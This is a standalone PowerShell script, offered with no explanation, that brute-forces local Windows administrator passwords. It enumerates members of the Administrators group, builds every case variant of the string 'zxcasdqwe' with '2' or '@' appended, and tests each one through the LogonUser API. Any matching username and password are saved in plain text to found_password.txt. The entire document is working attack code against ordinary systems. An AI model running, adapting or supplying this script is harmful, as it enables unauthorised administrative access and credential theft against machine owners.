Add-Type @"
using System;
using System.Runtime.InteropServices;
public class LogonCheck {
    [DllImport("advapi32.dll", SetLastError=true, CharSet=CharSet.Unicode)]
    public static extern bool LogonUser(
        string lpszUsername, string lpszDomain, string lpszPassword,
        int dwLogonType, int dwLogonProvider, out IntPtr phToken);
    [DllImport("kernel32.dll")]
    public static extern bool CloseHandle(IntPtr hObject);
    public static bool Check(string user, string domain, string pass, int logonType) {
        IntPtr hToken = IntPtr.Zero;
        bool ok = LogonUser(user, domain, pass, logonType, 0, out hToken);
        if (hToken != IntPtr.Zero) CloseHandle(hToken);
        return ok;
    }
}
"@

$adminSid = "S-1-5-32-544"
$adminUsers = New-Object System.Collections.Generic.List[string]
try {
    $grp = Get-LocalGroup | Where-Object { $_.SID.Value -eq $adminSid }
    if ($grp) {
        Get-LocalGroupMember -Group $grp.Name -ErrorAction SilentlyContinue | ForEach-Object {
            $n = $_.Name.Split('\')[-1]
            if (-not $adminUsers.Contains($n)) { $adminUsers.Add($n) }
        }
    }
} catch {}
foreach ($fb in @("Administrator")) {
    if (-not $adminUsers.Contains($fb)) { $adminUsers.Add($fb) }
}
Write-Host "[Z] admin candidates: $($adminUsers -join ', ')" -ForegroundColor Cyan

$base  = "zxcasdqwe"
$tails = @("2", "@")

$candidates = New-Object System.Collections.Generic.List[string]
$n = $base.Length
$total = 1 -shl $n
for ($mask = 0; $mask -lt $total; $mask++) {
    $chars = New-Object char[] $n
    for ($i = 0; $i -lt $n; $i++) {
        $c = $base[$i]
        if (($mask -shr $i) -band 1) { $chars[$i] = [char]::ToUpper($c) }
        else                        { $chars[$i] = [char]::ToLower($c) }
    }
    $cv = -join $chars
    foreach ($t in $tails) { $candidates.Add($cv + $t) }
}
$candidates = $candidates | Sort-Object -Unique
Write-Host "[Z] password candidates: $($candidates.Count)" -ForegroundColor Cyan

$foundUser = $null
$foundPass = $null
foreach ($u in $adminUsers) {
    Write-Host "[Z] trying user: $u" -ForegroundColor Yellow
    $idx = 0
    foreach ($pwd in $candidates) {
        $idx++
        Write-Progress -Activity "Bruteforcing $u" -Status "$idx / $($candidates.Count)" -PercentComplete (($idx / $candidates.Count) * 100)
        if ([LogonCheck]::Check($u, ".", $pwd, 2) -or [LogonCheck]::Check($u, ".", $pwd, 3)) {
            $foundUser = $u
            $foundPass = $pwd
            Write-Host "`n[+] MATCH -> user: $u | pass: $pwd" -ForegroundColor Green
            break
        }
    }
    Write-Progress -Activity "Bruteforcing $u" -Completed
    if ($foundPass) { break }
}

if ($foundPass) {
    "user=$foundUser`npass=$foundPass" | Out-File -FilePath "found_password.txt" -Encoding UTF8
    Write-Host "[Z] SAVED -> found_password.txt" -ForegroundColor Green
    Write-Host "[Z] USER: $foundUser" -ForegroundColor Green
    Write-Host "[Z] PASS: $foundPass" -ForegroundColor Green
} else {
    Write-Host "[Z] not found among $($candidates.Count) variants" -ForegroundColor Red
}
